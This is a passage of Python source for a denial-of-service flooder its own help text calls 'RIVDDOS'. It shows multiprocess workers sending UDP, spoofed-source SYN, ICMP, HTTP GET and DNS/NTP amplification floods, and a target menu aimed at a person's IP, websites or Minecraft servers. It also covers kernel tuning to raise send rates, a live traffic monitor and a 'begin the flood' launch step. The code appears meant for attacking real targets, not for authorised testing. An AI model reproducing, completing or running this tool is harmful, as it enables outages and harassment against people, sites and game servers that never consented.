        ctr.add(b, p, e, False, True)
        if t:
            ctr.to.value += t
            ctr.rc.value += self.reconn
            self.reconn = 0


# ----------------------------------------------------------------- workers --
def worker(cfg, stop, ctr, seed):
    chans = []
    for kind in cfg["channels"]:
        try:
            if kind in ("udp", "bypass"):
                c = UdpSender(cfg["ip"], cfg["port"], cfg["size"], seed, cfg["sndbuf"],
                              cfg["pool"], kind == "bypass")
                c.open()
            elif kind == "syn":
                c = SynSender(cfg["ip"], cfg["port"], seed, cfg["sndbuf"],
                              cfg["syn_src"], cfg["prefix"], cfg["local"], cfg["pool"])
                c.open()
            elif kind == "icmp":
                c = IcmpSender(cfg["ip"], seed, cfg["sndbuf"], cfg["pool"])
                c.open()
            elif kind in ("dns", "ntp"):
                c = AmpSender(cfg["ip"], cfg["port"], seed, cfg["sndbuf"], cfg["pool"],
                              kind, cfg.get("to_target", False))
                c.open()
            else:
                c = HttpSender(cfg["ip"], cfg["port"], seed, cfg["keepalive"],
                               cfg.get("host"), cfg.get("tls", False), ctr,
                               cfg.get("timeout") or HTTP_TIMEOUT, cfg.get("slots", HTTP_SLOTS))
                c.open()
        except (OSError, MemoryError):
            ctr.dead.value += 1
            continue
        chans.append(c)
    if not chans:
        return
    try:
        while not stop.is_set():
            for c in chans:
                if c.http:
                    c.burst(HTTP_BATCH)          # writes the counters itself
                else:
                    ctr.add(*c.burst(SEND_BATCH), c.syn, False)
    finally:
        for c in chans:
            c.close()


def proc_worker(cfg, stop, ctr, threads):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    base = os.getpid() << 22
    crew = [Thread(target=worker, args=(cfg, stop, ctr, base + i), daemon=True)
            for i in range(threads)]
    for t in crew:
        t.start()
    for t in crew:
        t.join()


class Flag:
    """Stop switch without a semaphore - exits clean, no leaked semaphores."""

    def __init__(self):
        self.v = mp.Value("b", 0, lock=False)

    def set(self):
        self.v.value = 1

    def is_set(self):
        return bool(self.v.value)


class Counters:
    def __init__(self):
        self.b = mp.Value("Q", 0, lock=False)
        self.p = mp.Value("Q", 0, lock=False)
        self.sb = mp.Value("Q", 0, lock=False)
        self.sp = mp.Value("Q", 0, lock=False)
        self.err = mp.Value("Q", 0, lock=False)
        self.dead = mp.Value("Q", 0, lock=False)
        self.hb = mp.Value("Q", 0, lock=False)
        self.hp = mp.Value("Q", 0, lock=False)
        self.rc = mp.Value("Q", 0, lock=False)
        self.to = mp.Value("Q", 0, lock=False)

    def add(self, b, p, e, syn, http=False):
        self.b.value += b
        self.p.value += p
        if e:
            self.err.value += e
        if syn:
            self.sb.value += b
            self.sp.value += p
        if http:
            self.hb.value += b
            self.hp.value += p


def bar(v, peak, cells=26):
    n = 0 if peak <= 0 else min(int(v / peak * cells), cells)
    return grad("█" * n, CYAN, PURP) + paint("░" * (cells - n), DIM)


def spark(hist):
    """Historical pps trend - the newest sample is on the right."""
    top = max(hist) or 1.0
    blocks = "▁▂▃▅▆▇█"
    out = []
    for v in hist:
        i = min(int(v / top * (len(blocks) - 1)), len(blocks) - 1)
        out.append(paint(blocks[i], DIM if v == 0 else PURP) if v else paint("·", DIM))
    return "".join(out)


def verdict(ok, fail, to):
    """Honest read of the last sample window, from measured syscall outcomes."""
    total = ok + fail + to
    if not total:
        return (paint("○ idle", DIM), "nothing attempted in the last second")
    ratio = ok / total
    if not ok and to >= fail:
        return (paint("○ silent", PINK),
                "connects time out - nothing answers on that port, try -m udp or -m syn")
    if to > ok:
        return (paint("● slow", PURP), "more handshakes time out than finish - raise --timeout")
    if ratio >= 0.99:
        return (grad("● healthy"), "every send was accepted by the kernel")
    if not fail:
        return (paint("● flaky", PURP), "some handshakes time out - raise --timeout or lower -n")
    if ratio >= 0.90:
        return (paint("● flaky", PURP), "some sends are being refused")
    if ratio >= 0.50:
        return (paint("● degraded", PINK), "most sends are being refused - lower -n")
    return (paint("● failing", RED), "the kernel is refusing nearly every send")


def monitor(ctr, stop, show_syn, show_http, box):
    from collections import deque
    hist = deque([0.0] * 32, maxlen=32)
    pb = pp = psp = pe = psb = phb = php = prc = pto = 0
    peak = 1.0
    peak_pps = 0.0
    t0 = last = time.monotonic()
    first = True
    while not stop.is_set():
        time.sleep(1.0)
        now = time.monotonic()
        dt = now - last or 1.0
        cb, cp, ce = ctr.b.value, ctr.p.value, ctr.err.value
        cto = ctr.to.value
        csb, csp = ctr.sb.value, ctr.sp.value
        chb, chp, crc = ctr.hb.value, ctr.hp.value, ctr.rc.value
        ok_p, fail_p = max(cp - pp, 0), max(ce - pe, 0)
        to_p = max(cto - pto, 0)
        mbps, pps = max(cb - pb, 0) / dt / 1e6, ok_p / dt
        peak = max(peak, mbps)
        if pps > peak_pps:
            peak_pps = pps
        box[0] += max(cb - pb, 0)
        box[1] += ok_p
        box[2] += fail_p
        box[3] += to_p
        hist.append(pps)
        el = int(now - t0)

        tag, why = verdict(ok_p, fail_p, to_p)
        l0 = ("  " + grad(f"{mbps:>8,.2f}") + paint(" Mb/s ", GREY) + bar(mbps, peak)
              + grad(f"{pps:>11,.0f}") + paint(" pps sent", GREY)
              + paint("  ·  peak ", GREY) + grad(f"{peak_pps:,.0f}", PURP, PINK))
        tot = box[0]
        tot_txt = f"{tot / 1e6:,.2f} Mb" if tot < 1e9 else f"{tot / 1e9:,.2f} Gb"
        l1 = ("  " + paint(f"{el // 60:02d}:{el % 60:02d}", DIM)
              + paint("  ·  total ", GREY) + grad(tot_txt, CYAN, PURP)
              + paint("  ·  fail ", GREY) + paint(f"{fail_p:,}", GREY))
        if show_syn:
            l1 += (paint("  ·  syn ", GREY) + grad(f"{max(csp - psp, 0) / dt:,.0f}", PURP, PINK)
                   + paint(" pps", GREY))
        if show_http:
            l1 += (paint("  ·  http ", GREY) + grad(f"{max(chp - php, 0) / dt:,.0f}", CYAN, PURP)
                   + paint(" req/s", GREY)
                   + paint("  ·  reconn ", GREY) + paint(f"{max(crc - prc, 0):,}", GREY)
                   + paint("  ·  to ", GREY) + paint(f"{to_p:,}", GREY))
        l1 += "  ·  " + tag
        if ctr.dead.value:
            l1 += paint(f"  ·  dead {ctr.dead.value}", PINK)
        l2 = "  " + paint("trace ", DIM) + spark(list(hist)) + paint("  " + why, DIM)
        if not first:
            sys.stdout.write(f"{ESC}2A")
        first = False
        sys.stdout.write(f"{EL}\r{l0}\n{EL}\r{l1}\n{EL}\r{l2}")
        sys.stdout.flush()
        pb, pp, pe, psb, psp, last = cb, cp, ce, csb, csp, now
        pto = cto
        phb, php, prc = chb, chp, crc
    print()


# -------------------------------------------------------------------- main --
TUNING = (
    ("net.core.wmem_max", "16777216"),
    ("net.core.rmem_max", "16777216"),
    ("net.core.wmem_default", "8388608"),
    ("net.core.rmem_default", "8388608"),
    ("net.core.netdev_max_backlog", "50000"),
    ("net.ipv4.tcp_tw_reuse", "1"),
    ("net.ipv4.ip_local_port_range", "1024 65535"),
)


def tune_kernel(force=False):
    """Raise the socket buffer ceilings - they cap throughput before the app does."""
    if os.name == "nt" or sys.platform != "linux":
        return
    if not force:
        cur = sysctl("net.core.wmem_max")
        print("  " + paint("kernel buffers", GREY) + paint(f"  wmem_max {cur or '?'}", DIM))
        if not args_yes():
            idx = menu("KERNEL", [
                ("tune", "wmem/rmem 16 MB, backlog 50000, port range 1024-65535"),
                ("skip", "leave the system as it is"),
            ])
            if idx != 0:
                return
    ok = 0
    for key, val in TUNING:
        if os.system(f"sysctl -w {key}={val} >/dev/null 2>&1") == 0:
            ok += 1
    if ok:
        print("  " + paint(f"tuned {ok}/{len(TUNING)} sysctls", CYAN))
    else:
        print("  " + paint("sysctl unavailable - run as root to tune", PINK))


def sysctl(key):
    try:
        with open("/proc/sys/" + key.replace(".", "/")) as fh:
            return fh.read().strip()
    except OSError:
        return None


def args_yes():
    return getattr(args_yes, "v", False)


def pick_target():
    global HOST_NAME
    header()
    idx = menu("TARGET", [
        ("Person / raw IP", "direct IPv4 address"),
        ("Website", "domain, resolved automatically"),
        ("Minecraft server", "SRV record + port 25565"),
    ])
    if idx < 0:
        die("cancelled")

    host, port = None, None

    if idx == 0:
        raw = ask("IPv4 address ")
        if not is_ipv4(raw):
            die(f"{raw!r} is not a valid IPv4 address")
        return raw, None, "ip"

    if idx == 1:
        raw = ask("domain  (example.com) ")
        raw = raw.replace("https://", "").replace("http://", "").split("/")[0]
        ip = resolve(raw)
        HOST_NAME = raw
        port_hit, ms = tcp_probe(ip, (443, 80))
        rows = [("domain", paint(raw, WHITE)), ("address", paint(ip, CYAN))]
        if port_hit:
            rows.append(("reachable", paint(f"tcp/{port_hit} · {ms:.0f} ms", CYAN)))
            port = port_hit
        else:
            rows.append(("reachable", paint("no answer on 80/443", PINK)))
        print()
        panel("WEBSITE", rows)
        note("web services answer on 80/443 · udp hits the same host")
        return ip, port, "web"

    raw = ask("server address (host or host:port) ")
    if ":" in raw:
        raw, p = raw.rsplit(":", 1)
        if p.isdigit():
            port = int(p)
    if not raw:
        die("cancelled")
    ip = resolve(raw)
    if port is None:
        for _, _, pt, target in srv_lookup(raw):
            if target:
                ip = resolve(target.rstrip("."))
                port = pt
                break
    port = port or MC_PORT

    print()
    try:
        st, ms = mc_status(ip, port)
        ver = (st.get("version") or {}).get("name", "?")
        pl = st.get("players") or {}
        motd = re.sub("§.", "", flat_motd(st.get("description", ""))).strip().split("\n")[0]
        panel("MINECRAFT", [
            ("server", paint(raw, WHITE)),
            ("address", paint(f"{ip}:{port}", CYAN)),
            ("version", paint(str(ver), WHITE)),
            ("players", paint(f"{pl.get('online', '?')} / {pl.get('max', '?')}", CYAN)),
            ("ping", paint(f"{ms:.0f} ms", WHITE)),
            ("motd", paint(motd[:42] or "-", GREY)),
        ])
    except (OSError, ValueError, KeyError, IndexError):
        warn("status ping failed - server may be down or behind a proxy")
        panel("MINECRAFT", [("server", paint(raw, WHITE)), ("address", paint(f"{ip}:{port}", CYAN))])
    return ip, port, "mc"


def pick_settings(ip, port, kind, args):
    rows = []
    mode = args.mode
    if mode is None and args.max:
        mode = "all"
    if mode is None:
        suggest = suggest_mode(port)
        layers = dict((n, l) for n, l, _ in VECTOR_HELP)
        print()
        print("  " + paint("VECTORS", CYAN) + paint("   match the layer to the service", DIM))
        print()
        for name, layer, what in VECTOR_HELP:
            mark = paint("  <- suggested", PINK) if name == suggest else ""
            print("  " + paint(f"{name:<6}", WHITE if name == suggest else PINK)
                  + paint(f"{layer:<6}", PURP) + paint(what, GREY) + mark)
        print()
        print("  " + paint("PORT MAP", CYAN) + paint("   L7 = application, L4 = transport / raw", DIM))
        print()
        for p_no, (svc, layer, fit) in sorted(PORT_INFO.items()):
            print("  " + paint(f"{p_no:<6}", WHITE) + paint(f"{svc:<20}", GREY)
                  + paint(f"{layer:<6}", PURP) + paint(f"-> {fit}", DIM))
        print()
        print("  " + paint("everything else: 1-65535 whole range · 0 in the port prompt", DIM))
        print()
        note("enter keeps the suggestion · arrows change it · esc backs out")
        print()
        idx = menu("VECTOR", [(n, f"{layer:<6} {what}") for n, layer, what in VECTOR_HELP],
                   start=MODE_ORDER.index(suggest))
        if idx < 0:
            die("cancelled")
        mode = MODE_ORDER[idx]
        why = "all 65535 ports" if not port else PORT_INFO.get(port, ("unknown service",))[0]
        header()
        panel("VECTOR", [
            ("chosen", paint(f"{mode}   {layers[mode]}", PINK)),
            ("port", paint(f"{port or 'all'}", WHITE)),
            ("why", paint(why, GREY)),
        ], foot=[paint("the help list is out of the way now", DIM)])
    chans = {"udp": ["udp"], "bypass": ["bypass"], "syn": ["syn"], "http": ["http"],
             "dns": ["dns"], "ntp": ["ntp"], "icmp": ["icmp"],
             "both": ["udp", "syn"], "all": ["udp", "syn", "http"]}[mode]

    if "http" in chans and not port:
        port = HTTP_PORT
        warn(f"no port given - using {HTTP_PORT} for the http vector")
    if mode == "dns" and not port:
        port = 53
    if mode == "ntp" and not port:
        port = 123
    if mode in ("icmp",):
        port = None
    if args.size:
        size = args.size
    elif mode in ("syn", "icmp"):
        size = 0
    elif mode == "http":
        size = HTTP_BATCH
    elif args.max:
        size = DEFAULT_SIZE
    else:
        print()
        size = ask_int("bytes per packet", DEFAULT_SIZE, 1, MTU_MAX, " B")

    http_only = chans == ["http"]
    d_thr = HTTP_THR if http_only else DEFAULT_THR
    d_proc = HTTP_PROC if http_only else DEFAULT_PROC
    print()
    if args.max or args.yes:
        threads, procs = args.threads or d_thr, args.procs or d_proc
    else:
        threads = args.threads or ask_int("threads per process", d_thr, 1, MAX_THR)
        procs = args.procs or ask_int("processes", d_proc, 1, MAX_PROC)

    keepalive = False
    if "http" in chans and (args.http_mode or args.max or args.yes):
        keepalive = args.http_mode == "keep-alive"
    elif "http" in chans:
        print()
        idx = menu("HTTP MODE", [
            ("per-request", "fresh connection each hit - stronger, answers nothing"),
            ("keep-alive", "reuse the connection - higher rate, fewer handshakes"),
        ])
        if idx < 0:
            die("cancelled")
        keepalive = idx == 1

    syn_src, prefix, local, fallback = "random", None, None, None
    raw_need = [k for k in chans if k in ("syn", "icmp")]
    if raw_need and not can_raw():
        fallback = ("run the terminal as Administrator" if os.name == "nt"
                    else "run with sudo")
        chans = [k for k in chans if k not in ("syn", "icmp")]
        mode = "both" if chans == ["udp", "http"] else (chans[0] if chans else "udp")
        size = size or DEFAULT_SIZE
        warn(f"no raw socket - {fallback} for {'/'.join(raw_need)} · continuing without it")
    if "syn" in chans:
        syn_src = args.syn_src or "random"
        if args.syn_src is None and not (args.max or args.yes):
            idx = menu("SOURCE IP", [
                ("random", "spoofed, kernel stays quiet - best"),
                ("local", "your real address"),
                ("prefix", "spoof inside a /24 you own"),
            ])
            if idx < 0:
                die("cancelled")
            syn_src = ("random", "local", "prefix")[idx]
        if syn_src == "prefix" or (syn_src not in ("random", "local") and syn_src):
            prefix = parse_prefix(syn_src if syn_src not in ("random", "local") else ask("prefix (10.0.0) "))
        elif syn_src == "local":
            local = local_ip(ip)

    print()
    panel("CONFIGURATION", rows + [
        ("target", paint(f"{ip}:{port}" if port else f"{ip} · all ports", WHITE)),
        ("vector", paint(mode.upper(), PINK)),
        ("layer", paint(dict((n, l) for n, l, _ in VECTOR_HELP)[mode], PURP)),
        ("http", paint("keep-alive" if keepalive else
                       ("per-request" if "http" in chans else "n/a"), WHITE)),
        ("payload", paint("http GET" if mode == "http" else
                          (f"{size} B" if size else "random 1-1472 B"), WHITE)),
        ("workers", paint(f"{procs} × {threads}", WHITE)),
        ("sockets", paint(f"{args.pool or POOL_DEF} per worker", WHITE)),
        ("source", paint(syn_src if "syn" in chans else "n/a", WHITE)),
    ] + ([("fallback", paint(f"syn off - {fallback}", PINK))] if fallback else [])
      + [("", "")] * 0,
      foot=[paint("enter to launch   ·   ctrl-c to stop", DIM)])

    tls_on = "http" in chans and (args.tls == "on"
                                  or (args.tls == "auto" and port in TLS_PORTS))
    cfg = dict(ip=ip, port=port, size=size, sndbuf=DEFAULT_BUF, fallback=fallback,
               tls=tls_on, timeout=args.timeout or HTTP_TIMEOUT,
               slots=HTTP_SLOTS if chans == ["http"] else MIXED_SLOTS,
               channels=chans, host=args.host_hdr or HOST_NAME,
               pool=args.pool or POOL_DEF,
               show_http="http" in chans,
               keepalive=keepalive, syn_src=syn_src, prefix=prefix, local=local,
               threads=threads, procs=procs,
               to_target=bool(args.amp_target))
    return cfg, mode


def launch(cfg, mode):
    header()
    scheme = "https://" if cfg.get("tls") else ("http://" if cfg.get("show_http") else "")
    print("  " + paint("flooding ", GREY) + paint(scheme, GREY) + grad(cfg["ip"])
          + paint(f":{cfg['port']}" if cfg["port"] else "", GREY))
    if cfg.get("fallback"):
        print("  " + paint(f"syn off - {cfg['fallback']} · running udp only", PINK))
    print()
    print()

    stop = Flag()
    ctr = Counters()
    box = [0, 0, 0, 0]
    jobs = []
    for _ in range(cfg["procs"]):
        p = mp.Process(target=proc_worker, args=(cfg, stop, ctr, cfg["threads"]), daemon=True)
        p.start()
        jobs.append(p)

    signal.signal(signal.SIGINT, lambda *_: stop.set())
    show_http = cfg.get("show_http", False)
    mon = Thread(target=monitor,
                 args=(ctr, stop, "syn" in cfg["channels"], show_http, box), daemon=True)
    mon.start()
    t0 = time.monotonic()
    try:
        while not stop.is_set():
            time.sleep(0.2)
            if not any(p.is_alive() for p in jobs):
                break
    except KeyboardInterrupt:
        stop.set()
    stop.set()
    mon.join(1.5)
    for p in jobs:
        p.join(2.0)
    dur = max(time.monotonic() - t0, 0.001)

    rows = [
        ("target", grad(cfg["ip"]) + (paint(f":{cfg['port']}", GREY) if cfg["port"] else "")
         + (paint("  tls", GREY) if cfg.get("tls") else "")),
        ("volume", grad(f"{box[0] / 1e9:,.2f} Gb", CYAN, PURP)),
        ("packets", paint(f"{box[1]:,}", WHITE)),
        ("duration", paint(f"{dur:.1f} s", WHITE)),
        ("average", grad(f"{box[0] / dur / 1e6:,.2f} Mb/s", CYAN, PURP)
                    + paint(f" · {box[1] / dur:,.0f} pps sent", GREY)),
        ("failed", paint(f"{box[2]:,}", PINK if box[2] else GREY)
                    + paint(" send errors", DIM)),
    ]
    if box[3]:
        rows.append(("timed out", paint(f"{box[3]:,}", PINK)
                     + paint(" handshakes with no answer", DIM)))
    if cfg.get("show_http"):
        rows.append(("http", paint(f"{box[1] / dur:,.0f} req/s", WHITE)
                     + paint(f" · {ctr.rc.value:,} reconnects", GREY)))
    if cfg.get("fallback"):
        rows.append(("fallback", paint(f"syn off - {cfg['fallback']}", PINK)))
    if ctr.dead.value:
        rows.append(("dead workers", paint(str(ctr.dead.value), PINK)))
    rate = box[1] / max(box[1] + box[2], 1)
    if box[1] == 0 and box[3]:
        rows.append(("verdict", paint(f"{box[3]:,} handshakes timed out - nothing answers on port "
                                      f"{cfg['port'] or HTTP_PORT}, try -m udp", PINK)))
    elif box[1] == 0:
        rows.append(("verdict", paint("nothing left the socket - check the target and firewall", PINK)))
    elif rate >= 0.995:
        rows.append(("verdict", grad("clean - kernel accepted everything")))
    else:
        rows.append(("verdict", paint(f"{rate * 100:.1f}% accepted by the kernel, "
                                      f"{(1 - rate) * 100:.1f}% refused", PINK)))
    rows.append(("counted", paint("syscalls that returned OK - not confirmed arrivals", DIM)))
    print()
    panel("RESULT", rows, color=PURP)
    print()


def main():
    global HOST_NAME
    ap = argparse.ArgumentParser(description="RIVDDOS - neon cyber UDP + TCP SYN + HTTP GET flooder")
    ap.add_argument("-t", "--target")
    ap.add_argument("-p", "--port", type=int)
    ap.add_argument("-m", "--mode",
                    choices=("udp", "bypass", "syn", "http", "dns", "ntp", "icmp",
                             "both", "all"))
    ap.add_argument("--http-mode", choices=("per-request", "keep-alive"))
    ap.add_argument("--host-header", dest="host_hdr")
    ap.add_argument("--tls", choices=("auto", "on", "off"), default="auto",
                    help="auto: https on 443/8443 only")
    ap.add_argument("--timeout", type=float, default=0.0,
                    help="http connect/read guard in seconds (default 0.25)")
    ap.add_argument("-s", "--size", type=int, default=0)
    ap.add_argument("-n", "--threads", type=int, default=0)
    ap.add_argument("-P", "--procs", type=int, default=0)
    ap.add_argument("--pool", type=int, default=0, help="sockets per worker (default scaled)")
    ap.add_argument("--no-tune", action="store_true", help="skip the kernel tuning step")
    ap.add_argument("--amp-target", action="store_true",
                    help="dns/ntp: send at the target instead of public resolvers")
    ap.add_argument("--syn-src")
    ap.add_argument("-y", "--yes", action="store_true")
    ap.add_argument("-M", "--max", action="store_true",
                    help="max workers and max payload, no settings questions")
    args = ap.parse_args()

    sys.stdout.write(ESC + "?25l")
    try:
        if args.target:
            host = args.target
            port = args.port
            if is_ipv4(host):
                ip = host
            else:
                HOST_NAME = host
                ip = resolve(host)
                if port is None:
                    for _, _, pt, target in srv_lookup(host):
                        if target:
                            ip, port = resolve(target.rstrip(".")), pt
                            break
            if args.port is None and args.max:
                port = None
            cfg, mode = pick_settings(ip, port, "cli", args)
        else:
            ip, port, kind = pick_target()
            if args.port is not None:
                port = args.port
            else:
                print()
                note("port 0 = every port" if kind == "ip" else f"enter keeps {port}")
                port = ask_int("port", port or 0, 0, 65535) or None
                if kind == "ip":
                    port_help(port)
            cfg, mode = pick_settings(ip, port, kind, args)

        args_yes.v = args.yes
        if not args.no_tune:
            print()
            tune_kernel()
        if args.yes:
            pass
        else:
            print()
            if menu("LAUNCH", [("start", "begin the flood"), ("cancel", "back out")]) != 0:
                die("cancelled")
        launch(cfg, mode)
        print("  " + paint("done", DIM))
        print()
    except KeyboardInterrupt:
        print()
        print("  " + paint("interrupted", PINK))
        print()
        raise SystemExit(130)
    finally:
        sys.stdout.write(ESC + "?25h" + RESET)


if __name__ == "__main__":
    main()
